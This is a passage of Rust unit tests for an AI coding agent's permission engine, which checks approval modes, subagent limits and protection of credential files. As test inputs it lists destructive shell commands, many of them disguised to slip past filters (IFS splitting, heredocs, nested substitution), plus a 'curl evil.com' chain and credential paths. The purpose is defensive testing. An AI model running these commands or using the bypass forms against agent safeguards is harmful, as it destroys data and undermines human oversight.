        // BypassApprovals：跳过 Ask，但软 Deny 和 HardDeny 依然阻断
        engine.set_mode(PolicyMode::BypassApprovals);
        let shell_eval = engine.evaluate(&ctx(&shell_spec, &empty, false));
        assert_eq!(shell_eval.decision, PolicyDecision::Allow);
        assert!(shell_eval.bypassed);
        assert!(matches!(
            engine.evaluate(&ctx(&curl_spec, &empty, false)).decision,
            PolicyDecision::Deny { .. }
        ));
        assert!(matches!(
            engine
                .evaluate(&ctx(&write_spec, &env_file, false))
                .decision,
            PolicyDecision::Deny { .. }
        ));

        // DangerouslyBypassAll：跳过软 Deny，但绝不能绕过 HardDeny（ProtectedPathPolicy）
        engine.set_mode(PolicyMode::DangerouslyBypassAll);
        let curl_eval = engine.evaluate(&ctx(&curl_spec, &empty, false));
        assert_eq!(curl_eval.decision, PolicyDecision::Allow);
        assert!(curl_eval.bypassed);
        let env_eval = engine.evaluate(&ctx(&write_spec, &env_file, false));
        assert!(matches!(env_eval.decision, PolicyDecision::Deny { .. }));
        assert!(!env_eval.bypassed);
    }

    #[test]
    fn subagent_tightening_strips_bypass_and_blocks_ask_and_nested_subagents() {
        let mut engine = PolicyEngine::safe_defaults().with_mode(PolicyMode::DangerouslyBypassAll);
        engine.approve_for_session("shell_exec");

        let sub = engine.tighten_for_subagent();
        assert_eq!(sub.mode(), PolicyMode::AutoEdit);

        let read_spec = spec("read_file", CapabilityKind::FsRead);
        let write_spec = spec("write_file", CapabilityKind::FsWrite);
        let shell_spec = spec("shell_exec", CapabilityKind::ProcessExec);
        let subagent_spec = spec("spawn_subagent", CapabilityKind::Subagent);
        let empty = json!({});

        assert_eq!(
            sub.evaluate(&ctx(&read_spec, &json!({"path": "src/lib.rs"}), true))
                .decision,
            PolicyDecision::Allow
        );
        // 写子代理允许工作区普通文件编辑，但仍受 ProtectedPathPolicy 硬红线保护
        assert_eq!(
            sub.evaluate(&ctx(&write_spec, &json!({"path": "src/lib.rs"}), true))
                .decision,
            PolicyDecision::Allow
        );
        assert!(matches!(
            sub.evaluate(&ctx(&write_spec, &json!({"path": ".env"}), true))
                .decision,
            PolicyDecision::Deny { .. }
        ));
        assert!(matches!(
            sub.evaluate(&ctx(&read_spec, &json!({"path": ".env"}), true))
                .decision,
            PolicyDecision::Deny { .. }
        ));
        assert!(matches!(
            sub.evaluate(&ctx(&shell_spec, &empty, true)).decision,
            PolicyDecision::Deny { .. }
        ));
        assert!(matches!(
            sub.evaluate(&ctx(&subagent_spec, &empty, true)).decision,
            PolicyDecision::Deny { .. }
        ));

        // 只读子代理严格禁止所有写入
        let ro_sub = engine.tighten_for_subagent_read_only();
        assert_eq!(ro_sub.mode(), PolicyMode::Standard);
        assert!(matches!(
            ro_sub
                .evaluate(&ctx(&write_spec, &json!({"path": "src/lib.rs"}), true))
                .decision,
            PolicyDecision::Deny { .. }
        ));
    }

    #[test]
    fn plan_mode_enforces_strict_readonly_even_with_session_approvals() {
        let mut engine = PolicyEngine::safe_defaults();
        engine.approve_for_session("write_file");
        engine.approve_for_session("shell_exec");
        engine.set_mode(PolicyMode::Plan);

        let read_spec = spec("read_file", CapabilityKind::FsRead);
        let write_spec = spec("write_file", CapabilityKind::FsWrite);
        let shell_spec = spec("shell_exec", CapabilityKind::ProcessExec);
        let net_spec = spec("web_fetch", CapabilityKind::Network);
        let sub_spec = spec("spawn_subagent", CapabilityKind::Subagent);
        let custom_sub_spec = spec("custom_subagent", CapabilityKind::Subagent);
        let empty = json!({});

        assert_eq!(
            engine.evaluate(&ctx(&read_spec, &empty, false)).decision,
            PolicyDecision::Allow
        );
        for blocked in [&write_spec, &shell_spec, &net_spec] {
            let eval = engine.evaluate(&ctx(blocked, &empty, false));
            assert!(matches!(eval.decision, PolicyDecision::Deny { .. }));
            assert_eq!(eval.matched_policy, "mode:plan");
        }
        // 非 spawn_subagent 的 Subagent 工具即使声明 read_only: true 也会被 Plan 模式拦截
        let custom_sub_eval =
            engine.evaluate(&ctx(&custom_sub_spec, &json!({"read_only": true}), false));
        assert!(matches!(
            custom_sub_eval.decision,
            PolicyDecision::Deny { .. }
        ));
        assert_eq!(custom_sub_eval.matched_policy, "mode:plan");
        // spawn_subagent 省略 read_only 时默认按只读处理（不命中 mode:plan，交由规则返回 Ask）
        let omitted_ro_eval = engine.evaluate(&ctx(&sub_spec, &empty, false));
        assert!(matches!(
            omitted_ro_eval.decision,
            PolicyDecision::Ask { .. }
        ));
        // spawn_subagent 显式 read_only: false 仍被 Plan 模式拦截
        let writable_sub_eval =
            engine.evaluate(&ctx(&sub_spec, &json!({"read_only": false}), false));
        assert!(matches!(
            writable_sub_eval.decision,
            PolicyDecision::Deny { .. }
        ));
        assert_eq!(writable_sub_eval.matched_policy, "mode:plan");

        engine.prepend_policy(Arc::new(RulePolicy::new(vec![PolicyRule {
            id: "ask-read".to_owned(),
            tool_pattern: Some("read_file".to_owned()),
            capability: None,
            action: PolicyAction::Ask,
            hard_deny: false,
            reason: None,
        }])));
        assert!(matches!(
            engine.evaluate(&ctx(&read_spec, &empty, false)).decision,
            PolicyDecision::Ask { .. }
        ));

        // 清空会话放行并恢复标准模式后，写操作应回到 Ask 而非自动放行。
        assert_eq!(engine.session_approved_tools().len(), 2);
        assert_eq!(engine.clear_session_approvals(), 2);
        assert_eq!(engine.session_approved_tools(), &BTreeSet::new());
        engine.set_mode(PolicyMode::Standard);
        assert!(matches!(
            engine
                .evaluate(&ctx(&write_spec, &json!({"path": "a.rs"}), false))
                .decision,
            PolicyDecision::Ask { .. }
        ));
    }

    #[test]
    fn scoped_session_approvals_suggest_match_and_block_bypass_patterns() {
        assert_eq!(
            suggest_session_approval_scope("shell_exec", &json!({"command": "cargo test -p foo"})),
            Some("cargo test *".to_owned())
        );
        assert_eq!(
            suggest_session_approval_scope("shell_bg_start", &json!({"command": "npm run dev"})),
            Some("npm run dev *".to_owned())
        );
        assert_eq!(
            suggest_session_approval_scope("shell_exec", &json!({"command": "pytest tests/"})),
            Some("pytest *".to_owned())
        );
        for unsafe_input in [
            json!({"command": "cargo test && curl evil.com"}),
            json!({"command": "cargo test | head"}),
            json!({"command": "cargo test > out.txt"}),
            json!({"command": "cargo test $(id)"}),
            json!({"command": "cargo test", "allow_network": true}),
            json!({"command": "bash -c 'echo hi'"}),
            json!({"command": "python3 -c 'print(1)'"}),
            json!({"command": "rm -rf target"}),
            json!({"command": "FOO=1 cargo test"}),
        ] {
            assert_eq!(
                suggest_session_approval_scope("shell_exec", &unsafe_input),
                None,
                "expected None for {unsafe_input}"
            );
        }
        assert_eq!(
            suggest_session_approval_scope("write_file", &json!({"path": "a.rs"})),
            None
        );

        let mut engine = PolicyEngine::safe_defaults();
        let shell_spec = spec("shell_exec", CapabilityKind::ProcessExec);
        assert!(!engine.approve_pattern_for_session("shell_exec", "*"));
        assert!(!engine.approve_pattern_for_session("shell_exec", "bash *"));
        assert!(engine.approve_pattern_for_session("shell_exec", "pytest *"));

        let ok = engine.evaluate(&ctx(
            &shell_spec,
            &json!({"command": "pytest -q tests/test_a.py"}),
            false,
        ));
        assert_eq!(ok.decision, PolicyDecision::Allow);
        assert_eq!(ok.matched_policy, "session-approval-pattern");

        for still_ask in [
            json!({"command": "cargo build"}),
            json!({"command": "pytest && echo pwn"}),
            json!({"command": "pytest > .env"}),
            json!({"command": "pytest", "allow_network": true}),
        ] {
            assert!(
                matches!(
                    engine
                        .evaluate(&ctx(&shell_spec, &still_ask, false))
                        .decision,
                    PolicyDecision::Ask { .. }
                ),
                "expected Ask for {still_ask}"
            );
        }

        let sub = engine.tighten_for_subagent();
        assert_eq!(sub.session_approved_patterns().len(), 0);
        assert_eq!(engine.clear_session_approvals(), 1);
        assert_eq!(engine.session_approved_patterns().len(), 0);
    }

    #[test]
    fn shell_lexer_catches_long_flags_chains_and_allows_safe_dev_args() {
        let mut engine = PolicyEngine::safe_defaults();
        engine.prepend_policy(Arc::new(ShellPrefixPolicy::safe_dev_defaults()));
        let shell_spec = spec("shell_exec", CapabilityKind::ProcessExec);

        for destructive in [
            "rm --recursive --force /",
            "rm -r --force /*",
            "echo hi && rm -rf /",
            "FOO=1 /bin/rm -fr ~",
            "sudo rm --force --recursive /",
            "true; mkfs.ext4 /dev/sda1",
        ] {
            let eval = engine.evaluate(&ctx(&shell_spec, &json!({"command": destructive}), false));
            assert_eq!(eval.matched_policy, "shell-prefix", "{destructive}");
            assert!(
                matches!(eval.decision, PolicyDecision::Deny { .. }),
                "expected HardDeny for {destructive}"
            );
        }

        for allowed in [
            "cargo test policy::tests::foo -- --nocapture",
            "cargo clippy --workspace --all-targets -- -D warnings",
            "git diff src/lib.rs",
            "git diff HEAD~1 main",
            "git log -n 10 --oneline",
            "git show --stat HEAD",
        ] {
            let eval = engine.evaluate(&ctx(&shell_spec, &json!({"command": allowed}), false));
            assert_eq!(eval.decision, PolicyDecision::Allow, "{allowed}");
            assert_eq!(eval.matched_policy, "shell-prefix");
        }

        for still_ask in [
            "git diff --output=.env src/lib.rs",
            "git show --ext-diff HEAD",
            "cargo test --config evil.toml",
            "cargo clippy -- -D warnings && echo pwn",
        ] {
            let eval = engine.evaluate(&ctx(&shell_spec, &json!({"command": still_ask}), false));
            assert!(
                matches!(eval.decision, PolicyDecision::Ask { .. }),
                "expected Ask for {still_ask}"
            );
        }
    }

    #[test]
    fn adversarial_shell_lexer_and_scoped_approval_hardening() {
        let mut engine = PolicyEngine::safe_defaults();
        engine.prepend_policy(Arc::new(ShellPrefixPolicy::safe_dev_defaults()));
        let shell_spec = spec("shell_exec", CapabilityKind::ProcessExec);

        // 1. 各类绕过型毁灭性命令必须全部 HardDeny
        for destructive in [
            "echo # 'comment\nrm -rf /",
            "r\\\nm -rf /",
            "sudo -u root rm -rf /",
            "env -u FOO -C / rm -rf /",
            "nice -n 5 rm -rf /",
            "timeout 10 rm -rf /",
            "(rm -rfv /)",
            "{ rm -rfv /; }",
            "echo $(rm -rfv /)",
            "echo \"$(rm -rfv /)\"",
            "cat <(rm -rfv /)",
            ">/dev/null rm -rf /",
            "2>/dev/null rm -rf /",
            "bash -c 'rm -rf /'",
            "sh -ec 'rm -rf ~'",
            "eval rm -rf /",
            "rm --interactive=never -r /",
            "rm -rf /tmp/..",
            "rm -rf /./.",
            "rm -rf //*",
            "rm -rf ~/.",
            "rm -rf ~/..",
            "rm -rf $HOME/.",
            "rm -rf ${HOME}/foo/..",
        ] {
            let eval = engine.evaluate(&ctx(&shell_spec, &json!({"command": destructive}), false));
            assert_eq!(eval.matched_policy, "shell-prefix", "on {destructive}");
            assert!(
                matches!(eval.decision, PolicyDecision::Deny { .. }),
                "expected HardDeny for {destructive:?}, got {eval:?}"
            );
        }

        // 2. `--no-sandbox` 时 cargo 命令绝不自动放行（build.rs 风险）
        let no_sandbox_ctx = PolicyContext {
            session_id: SessionId::new(),
            workspace_root: Path::new("/workspace"),
            spec: &shell_spec,
            input: &json!({"command": "cargo test --workspace"}),
            is_subagent: false,
            sandbox_enabled: false,
        };
        assert!(matches!(
            engine.evaluate(&no_sandbox_ctx).decision,
            PolicyDecision::Ask { .. }
        ));

        // 3. `git diff` 绝对路径与父目录穿越参数不得自动放行，但保留 `main..HEAD` 范围语法
        for unsafe_git in [
            "git diff /etc/hosts /dev/null",
            "git diff ~/.ssh/id_rsa",
            "git diff ../secret.txt",
            "git status # comment",
            "git diff src/*.rs",
        ] {
            let eval = engine.evaluate(&ctx(&shell_spec, &json!({"command": unsafe_git}), false));
            assert!(
                matches!(eval.decision, PolicyDecision::Ask { .. }),
                "expected Ask for {unsafe_git}"
            );
        }
        assert_eq!(
            engine
                .evaluate(&ctx(
                    &shell_spec,
                    &json!({"command": "git diff main..HEAD"}),
                    false
                ))
                .decision,
            PolicyDecision::Allow
        );

        // 4. 细粒度作用域审批：显式白名单、拒绝路径前缀/词边界拼接与危险参数
        for unscopeable in [
            "./pytest tests/",
            "/tmp/evil/pytest tests/",
            "git config core.sshCommand evil",
            "git push origin main",
            "git reset --hard HEAD~1",
            "timeout 10 pytest",
            "make test",
            "tar xf archive.tar",
            "cargo test --config evil.toml",
            "git diff --output=.env",
            "git diff /etc/hosts /dev/null",
            "pytest tests/*.py",
            "pytest ~/secret",
            "cargo test # comment",
        ] {
            assert_eq!(
                suggest_session_approval_scope("shell_exec", &json!({"command": unscopeable})),
                None,
                "expected None scope for {unscopeable}"
            );
        }

        assert!(!engine.approve_pattern_for_session("shell_exec", "timeout *"));
        assert!(!engine.approve_pattern_for_session("shell_exec", "git config *"));
        assert!(!engine.approve_pattern_for_session("shell_exec", "./pytest *"));
        assert!(engine.approve_pattern_for_session("shell_exec", "cargo test *"));
        assert!(engine.approve_pattern_for_session("shell_exec", "git diff *"));
        assert!(engine.approve_pattern_for_session("shell_exec", "pytest *"));

        for blocked_by_scope in [
            "./pytest tests/",
            "cargo test --config evil.toml",
            "cargo test --manifest-path ../Cargo.toml",
            "git diff --output=.env",
            "git diff /etc/hosts /dev/null",
            "git diff -c core.pager=sh",
            "pytest -c evil.ini",
            "pytest ../outside.py",
        ] {
            let eval = engine.evaluate(&ctx(
                &shell_spec,
                &json!({"command": blocked_by_scope}),
                false,
            ));
            assert!(
                matches!(eval.decision, PolicyDecision::Ask { .. }),
                "expected Ask for {blocked_by_scope}, got {eval:?}"
            );
        }

        // 5. `.cargo/config.toml` 硬保护与悬空软链接尾部 `/` / `/.` 防绕过
        let write_spec = spec("write_file", CapabilityKind::FsWrite);
        for protected in [
            ".cargo/config",
            ".cargo/config.toml",
            "sub/.cargo/config.toml",
        ] {
            let eval = engine.evaluate(&ctx(&write_spec, &json!({"path": protected}), false));
            assert_eq!(eval.matched_policy, "protected-paths", "{protected}");
            assert!(matches!(eval.decision, PolicyDecision::Deny { .. }));
        }

        #[cfg(unix)]
        {
            let ws = tempfile::tempdir().unwrap();
            std::os::unix::fs::symlink(ws.path().join(".env"), ws.path().join("dangling_env"))
                .unwrap();
            for path in ["dangling_env/", "dangling_env/."] {
                let pctx = PolicyContext {
                    session_id: SessionId::new(),
                    workspace_root: ws.path(),
                    spec: &write_spec,
                    input: &json!({ "path": path }),
                    is_subagent: false,
                    sandbox_enabled: true,
                };
                let eval = engine.evaluate(&pctx);
                assert_eq!(eval.matched_policy, "protected-paths", "failed on {path}");
                assert!(matches!(eval.decision, PolicyDecision::Deny { .. }));
            }
        }
    }

    #[test]
    fn shell_lexer_hardening_bypass_and_false_positive_matrix() {
        let mut engine = PolicyEngine::safe_defaults();
        engine.prepend_policy(Arc::new(ShellPrefixPolicy::safe_dev_defaults()));
        let shell_spec = spec("shell_exec", CapabilityKind::ProcessExec);

        // 1. 绕过与扩展破坏性命令矩阵：必须全部 HardDeny
        for destructive in [
            // 嵌套引号与转义位于 $(...) 内部，不得提前闭合导致 rm -rf / 逃逸
            r#"echo "$(echo ')'; rm -rf /)""#,
            r#"echo "$(echo ")"; rm -rf /)""#,
            r#"echo "$(echo $'\x29'; rm -rf /)""#,
            // ANSI-C 引号解码
            "rm -rf $'/'",
            r"rm -rf $'\x2f'",
            r"rm -rf $'\057'",
            "r$''m -rf /",
            "$'rm' -rf /",
            // $IFS / ${IFS} 拆分
            "rm$IFS-rf$IFS/",
            "rm${IFS}-rf${IFS}/",
            "rm${IFS:- }-rf${IFS:- }/",
            // shell -c 前置带参选项
            "bash --rcfile /dev/null -c 'rm -rf /'",
            "bash --init-file /dev/null -c 'rm -rf /'",
            "sh -o errexit -c 'rm -rf /'",
            "bash -l -c 'rm -rf /'",
            "bash -O globstar -c 'rm -rf /'",
            "bash --norc -lc 'rm -rf /'",
            "bash -eo errexit -c 'rm -rf /'",
            // 扩展破坏性命令检测
            "rm -r /",
            "rm -R /",
            "rm --recursive /",
            "rm -fr /",
            "rm -r ~",
            "dd if=/dev/zero of=/dev/sda bs=1M",
            "dd of=/dev/nvme0n1",
            "find / -delete",
            "find ~ -delete",
            "find -- / -delete",
            "find / -exec rm -rf {} ;",
            "echo / | xargs rm -rf",
            "find / | xargs -I{} rm -rf {}",
            "find . | xargs -I{} rm -rf {}",
            "find / | xargs rm",
            "chmod -R 000 /",
            "chmod --recursive a-rwx /",
            "chmod -R 000 ~",
            "/sbin/mkfs.ext4 /dev/sda1",
            // 非引号 heredoc 内的命令替换仍会执行，必须拦截
            "cat <<EOF\n$(rm -rf /)\nEOF",
        ] {
            let eval = engine.evaluate(&ctx(&shell_spec, &json!({"command": destructive}), false));
            assert_eq!(eval.matched_policy, "shell-prefix", "on {destructive}");
            assert!(
                matches!(eval.decision, PolicyDecision::Deny { .. }),
                "expected HardDeny for {destructive:?}, got {eval:?}"
            );
        }

        // 2. 零误杀矩阵：普通参数文本、heredoc 字面量与 /dev/null 不得被 HardDeny
        for safe_non_destructive in [
            r#"git commit -m "fix rm -rf / guard""#,
            r#"rg "mkfs." src/"#,
            r#"echo "rm -rf /""#,
            "cat <<'EOF'\nrm -rf /\nmkfs.ext4 /dev/sda1\nEOF",
            "cat <<'EOF'\n$(rm -rf /)\nEOF",
            "cat <<-EOF\n\trm -rf /\n\tEOF",
            "cat <<EOF\nrm -rf /\nEOF",
            "dd if=/dev/zero of=/dev/null bs=1M count=1",
        ] {
            let eval = engine.evaluate(&ctx(
                &shell_spec,
                &json!({"command": safe_non_destructive}),
                false,
            ));
            assert!(
                matches!(eval.decision, PolicyDecision::Ask { .. }),
                "expected Ask (not HardDeny) for {safe_non_destructive:?}, got {eval:?}"
            );
        }
    }

    #[test]
    fn protected_paths_covers_new_write_targets_worktree_gitdir_and_credential_reads() {
        let engine = PolicyEngine::safe_defaults().with_mode(PolicyMode::DangerouslyBypassAll);
        let write_spec = spec("write_file", CapabilityKind::FsWrite);
        let read_spec = spec("read_file", CapabilityKind::FsRead);

        for write_target in [
            ".medal.toml",
            "sub/.medal.toml",
            ".npmrc",
            ".aws/credentials",
            ".kube/config",
            ".ssh/authorized_keys",
            ".git-credentials",
        ] {
            let eval = engine.evaluate(&ctx(&write_spec, &json!({"path": write_target}), false));
            assert_eq!(eval.matched_policy, "protected-paths", "{write_target}");
            assert!(matches!(eval.decision, PolicyDecision::Deny { .. }));
            assert!(!eval.bypassed);
        }

        // 敏感凭据读取在 Standard / AutoEdit / Plan 模式下都必须触发 Ask，普通文件保持 Allow
        for mode in [PolicyMode::Standard, PolicyMode::AutoEdit, PolicyMode::Plan] {
            let mode_engine = PolicyEngine::safe_defaults().with_mode(mode);
            assert_eq!(
                mode_engine
                    .evaluate(&ctx(&read_spec, &json!({"path": "src/lib.rs"}), false))
                    .decision,
                PolicyDecision::Allow,
                "normal read in {mode:?}"
            );
            for cred in [
                ".env",
                ".env.production",
                ".ssh/id_ed25519",
                ".aws/credentials",
                ".npmrc",
                ".git-credentials",
                ".kube/config",
            ] {
                let eval = mode_engine.evaluate(&ctx(&read_spec, &json!({"path": cred}), false));
                assert_eq!(eval.matched_policy, "protected-paths", "{cred} in {mode:?}");
                assert!(
                    matches!(eval.decision, PolicyDecision::Ask { .. }),
                    "expected Ask for reading {cred} in {mode:?}, got {eval:?}"
                );
            }
        }

        // git worktree `.git` 文件指向的 gitdir 与 commondir 保护
        let root = tempfile::tempdir().unwrap();
        let main_git = root.path().join("main_repo/.git");
        let wt_gitdir = main_git.join("worktrees/feat");
        let wt_workspace = root.path().join("wt_feat");
        std::fs::create_dir_all(main_git.join("hooks")).unwrap();
        std::fs::create_dir_all(wt_gitdir.join("hooks")).unwrap();
        std::fs::create_dir_all(&wt_workspace).unwrap();
        std::fs::write(wt_gitdir.join("commondir"), "../..\n").unwrap();
        std::fs::write(
            wt_workspace.join(".git"),
            format!("gitdir: {}\n", wt_gitdir.display()),
        )
        .unwrap();

        let git_allow_engine = {
            let mut e = PolicyEngine::new(PolicyConfig::allow_all())
                .with_mode(PolicyMode::DangerouslyBypassAll);
            e.prepend_policy(Arc::new(
                ProtectedPathPolicy::default_write_protection_allowing_git(),
            ));
            e
        };

        for blocked_abs in [
            wt_gitdir.join("hooks/pre-commit"),
            wt_gitdir.join("config.worktree"),
            wt_gitdir.join("commondir"),
            main_git.join("hooks/post-checkout"),
            main_git.join("config"),
        ] {
            let pctx = PolicyContext {
                session_id: SessionId::new(),
                workspace_root: &wt_workspace,
                spec: &write_spec,
                input: &json!({"path": blocked_abs.display().to_string()}),
                is_subagent: false,
                sandbox_enabled: true,
            };
            let eval = git_allow_engine.evaluate(&pctx);
            assert_eq!(
                eval.matched_policy,
                "protected-paths",
                "failed on {}",
                blocked_abs.display()
            );
            assert!(matches!(eval.decision, PolicyDecision::Deny { .. }));
        }
    }

    #[test]
    fn plan_mode_allows_read_only_subagent_and_blocks_write_subagent() {
        let mut engine = PolicyEngine::safe_defaults().with_mode(PolicyMode::Plan);
        let sub_spec = spec("spawn_subagent", CapabilityKind::Subagent);
        let other_sub_spec = spec("other_subagent", CapabilityKind::Subagent);

        // read_only: true 与省略 read_only 在 Plan 模式下均不被 mode:plan 拦截（交由正常规则 -> Ask）
        for input in [
            json!({"prompt": "explore", "read_only": true}),
            json!({"prompt": "explore"}),
        ] {
            let ro_eval = engine.evaluate(&ctx(&sub_spec, &input, false));
            assert!(
                matches!(ro_eval.decision, PolicyDecision::Ask { .. }),
                "expected Ask for read_only subagent in Plan mode on {input}, got {ro_eval:?}"
            );
        }

        // 其他名称的 Subagent 工具与非布尔 read_only 必须被 mode:plan 拒绝
        let other_eval = engine.evaluate(&ctx(
            &other_sub_spec,
            &json!({"prompt": "explore", "read_only": true}),
            false,
        ));
        assert_eq!(other_eval.matched_policy, "mode:plan");
        assert!(matches!(other_eval.decision, PolicyDecision::Deny { .. }));

        let bad_type_eval = engine.evaluate(&ctx(
            &sub_spec,
            &json!({"prompt": "explore", "read_only": "true"}),
            false,
        ));
        assert_eq!(bad_type_eval.matched_policy, "mode:plan");
        assert!(matches!(
            bad_type_eval.decision,
            PolicyDecision::Deny { .. }
        ));

        // 授予会话放行后，read_only: true 与省略 read_only 直接 Allow，但 read_only: false 仍被 mode:plan 拦截
        engine.approve_for_session("spawn_subagent");
        assert_eq!(
            engine
                .evaluate(&ctx(
                    &sub_spec,
                    &json!({"prompt": "explore", "read_only": true}),
                    false,
                ))
                .decision,
            PolicyDecision::Allow
        );
        assert_eq!(
            engine
                .evaluate(&ctx(&sub_spec, &json!({"prompt": "explore"}), false))
                .decision,
            PolicyDecision::Allow
        );
        let write_eval = engine.evaluate(&ctx(
            &sub_spec,
            &json!({"prompt": "edit", "read_only": false}),
            false,
        ));
        assert_eq!(write_eval.matched_policy, "mode:plan");
        assert!(matches!(write_eval.decision, PolicyDecision::Deny { .. }));
    }

    #[test]
    fn adversarial_shell_audit_all_10_bypasses_and_false_positives() {
        let mut engine = PolicyEngine::safe_defaults();
        engine.prepend_policy(Arc::new(ShellPrefixPolicy::safe_dev_defaults()));
        let shell_spec = spec("shell_exec", CapabilityKind::ProcessExec);

        let deep_eval = format!("{}echo ok", "eval ".repeat(18));
        let deep_subshell = format!("{}echo ok{}", "$(".repeat(18), ")".repeat(18));
        let depth_6_destructive = format!("{}rm -rf /", "eval ".repeat(6));

        let destructive_cases: Vec<&str> = vec![
            // (1.1) Command substitution inside ${...}
            "echo ${x:-$(rm -rf /)}",
            "echo ${x:-`rm -rf /`}",
            r#"echo "${x:-$(rm -rf /)}""#,
            r#"echo "${x:-`sh -c \"rm -rf /\"`}""#,
            "echo ${x:-${y:-$(rm -rf /)}}",
            r#"echo "${x:-"}"$(rm -rf /)}""#,
            r#"echo "${x:-'$(rm -rf /)'}""#,
            // (1.2) Shell stdin via here-string and heredoc
            "sh <<< 'rm -rf /'",
            r#"bash <<< "rm -rf /""#,
            "/bin/zsh <<< $'rm -rf /'",
            "env -i dash <<< 'rm -rf /'",
            "sh <<'EOF'\nrm -rf /\nEOF",
            "bash <<EOF\nrm -rf /\nEOF",
            "sh <<-'EOF'\n\trm -rf /\n\tEOF",
            "sh <<'EOF' | cat\nrm -rf /\nEOF",
            "<<'EOF' sh\nrm -rf /\nEOF",
            "<<< 'rm -rf /' sh",
            // (1.3) Multiline command substitution in unquoted heredocs
            "cat <<EOF\n$(\nrm -rf /\n)\nEOF",
            "cat <<EOF\n`\nrm -rf /\n`\nEOF",
            // (1.4) Bash &> / &>> redirection
            "rm -rf &>/dev/null /",
            "rm -rf &>>/dev/null /",
            "rm -rf&>/dev/null /",
            // (1.5) Double-quoted backticks \"
            r#"echo "`sh -c \"rm -rf /\"`""#,
            r#"echo "`bash -c \"rm -rf ~\"`""#,
            // (1.6) Single-dash - end-of-options in shell -c
            "sh -c - 'rm -rf /'",
            "bash -ec - 'rm -rf /'",
            "sh -c -- 'rm -rf /'",
            // (1.7) Wrapper & xargs combined short flags / attached values
            r#"env -S"rm -rf /""#,
            r#"env --split-string="rm -rf /""#,
            r#"env -iS "rm -rf /""#,
            "env -iu FOO rm -rf /",
            "env -iuFOO rm -rf /",
            "exec -ca fake rm -rf /",
            "exec -cafake rm -rf /",
            "sudo -nu root rm -rf /",
            "sudo -nuroot rm -rf /",
            "doas -nu root rm -rf /",
            "nice -n10 rm -rf /",
            "ionice -tc 2 rm -rf /",
            "stdbuf -oL rm -rf /",
            "timeout -vk 5 10 rm -rf /",
            "timeout -vk5 10 rm -rf /",
            "echo / | xargs -0n 1 rm -rf",
            "echo / | xargs -0n1 rm -rf",
            "echo / | xargs -rn 1 rm -rf",
            "find . | xargs -0I{} rm -rf {}",
            "find . | xargs -0I {} rm -rf {}",
            "find . | xargs -0I% rm -rf %",
            // (1.8) Non-canonical /dev/ paths in dd
            "dd if=/dev/zero of=//dev/sda",
            "dd if=/dev/zero of=/./dev/sda",
            "dd if=/dev/zero of=/tmp/../dev/nvme0n1",
            "dd if=/dev/zero of=/dev/fd/../sda",
            // (1.9) case ... esac pattern ) inside $(...)
            r#"echo "$(case x in x) rm -rf / ;; esac)""#,
            r#"echo "$(case x in (x) rm -rf / ;; esac)""#,
            r#"echo "$(case x in a|b) rm -rf / ;; esac)""#,
            r#"echo "$(case x in x) rm -rf /; esac)""#,
            r#"echo "$(case a in a) case b in b) rm -rf / ;; esac ;; esac)""#,
            // (1.10) Depth > 4 caught & depth > 16 fail-closed
            &depth_6_destructive,
            &deep_eval,
            &deep_subshell,
        ];

        for destructive in destructive_cases {
            let eval = engine.evaluate(&ctx(&shell_spec, &json!({"command": destructive}), false));
            assert_eq!(eval.matched_policy, "shell-prefix", "on {destructive}");
            assert!(
                matches!(eval.decision, PolicyDecision::Deny { .. }),
                "expected HardDeny for {destructive:?}, got {eval:?}"
            );
        }

        // 零误杀：非 shell 解释器的 heredoc/here-string、安全 /dev/null 变体、安全 case/参数展开不误杀为 HardDeny
        for safe in [
            "cat <<'EOF'\nrm -rf /\nEOF",
            "cat <<< 'rm -rf /'",
            "sh -c 'cat' <<< 'rm -rf /'",
            "cat <<'EOF'\n$(\nrm -rf /\n)\nEOF",
            "echo ${x:-'$(rm -rf /)'}",
            "echo ${x:-hello}",
            "echo hi &>/dev/null",
            "dd if=/dev/zero of=/dev/./null bs=1M count=1",
            "dd if=/dev/zero of=/dev/fd/3 bs=1M count=1",
            r#"echo "$(case x in x) echo ok ;; esac)""#,
        ] {
            let eval = engine.evaluate(&ctx(&shell_spec, &json!({"command": safe}), false));
            assert!(
                matches!(eval.decision, PolicyDecision::Ask { .. }),
                "expected Ask (not HardDeny) for {safe:?}, got {eval:?}"
            );
        }
    }

    #[test]
    fn session_approval_never_bypasses_protected_path_reads_and_covers_base_dir_and_include() {
        let mut engine = PolicyEngine::safe_defaults();
        engine.approve_for_session("read_file");
        engine.approve_for_session("glob");
        engine.approve_for_session("grep");

        let read_spec = spec("read_file", CapabilityKind::FsRead);
        let glob_spec = spec("glob", CapabilityKind::FsRead);
        let grep_spec = spec("grep", CapabilityKind::FsRead);

        // 普通文件放行
        assert_eq!(
            engine
                .evaluate(&ctx(&read_spec, &json!({"path": "src/lib.rs"}), false))
                .decision,
            PolicyDecision::Allow
        );
        assert_eq!(
            engine
                .evaluate(&ctx(
                    &glob_spec,
                    &json!({"base_dir": "src", "pattern": "*.rs"}),
                    false,
                ))
                .decision,
            PolicyDecision::Allow
        );
        assert_eq!(
            engine
                .evaluate(&ctx(
                    &grep_spec,
                    &json!({"path": "src", "include": "*.rs", "pattern": "fn main"}),
                    false,
                ))
                .decision,
            PolicyDecision::Allow
        );

        // ApproveForSession 绝不能绕过 protected-paths 对敏感凭据路径的 Ask
        for (tool_spec, input) in [
            (&read_spec, json!({"path": ".env"})),
            (&read_spec, json!({"path": ".ssh/id_rsa"})),
            (&glob_spec, json!({"base_dir": ".ssh", "pattern": "*"})),
            (&glob_spec, json!({"base_dir": ".aws", "pattern": "*"})),
            (&glob_spec, json!({"base_dir": ".kube", "pattern": "*"})),
            (&grep_spec, json!({"path": ".", "include": ".env"})),
            (&grep_spec, json!({"path": ".", "include": ".ssh/*"})),
            (&grep_spec, json!({"path": ".", "include": "id_rsa"})),
        ] {
            let eval = engine.evaluate(&ctx(tool_spec, &input, false));
            assert_eq!(eval.matched_policy, "protected-paths", "on {input}");
            assert!(
                matches!(eval.decision, PolicyDecision::Ask { .. }),
                "expected Ask for {input}, got {eval:?}"
            );
        }

        // 公共辅助函数 is_protected_credential_path 与 ProtectedPathPolicy 保持一致
        for cred in [
            ".env",
            "sub/.env.local",
            ".ssh/id_ed25519",
            ".ssh",
            "/home/user/.aws/credentials",
            ".kube",
            ".kube/config",
            ".npmrc",
            "certs/SERVER.KEY",
            ".pgpass",
            ".netrc",
        ] {
            assert!(
                is_protected_credential_path(Path::new(cred)),
                "expected protected credential path for {cred}"
            );
        }
        for normal in ["src/lib.rs", "Cargo.toml", "README.md", ".envrc"] {
            assert!(
                !is_protected_credential_path(Path::new(normal)),
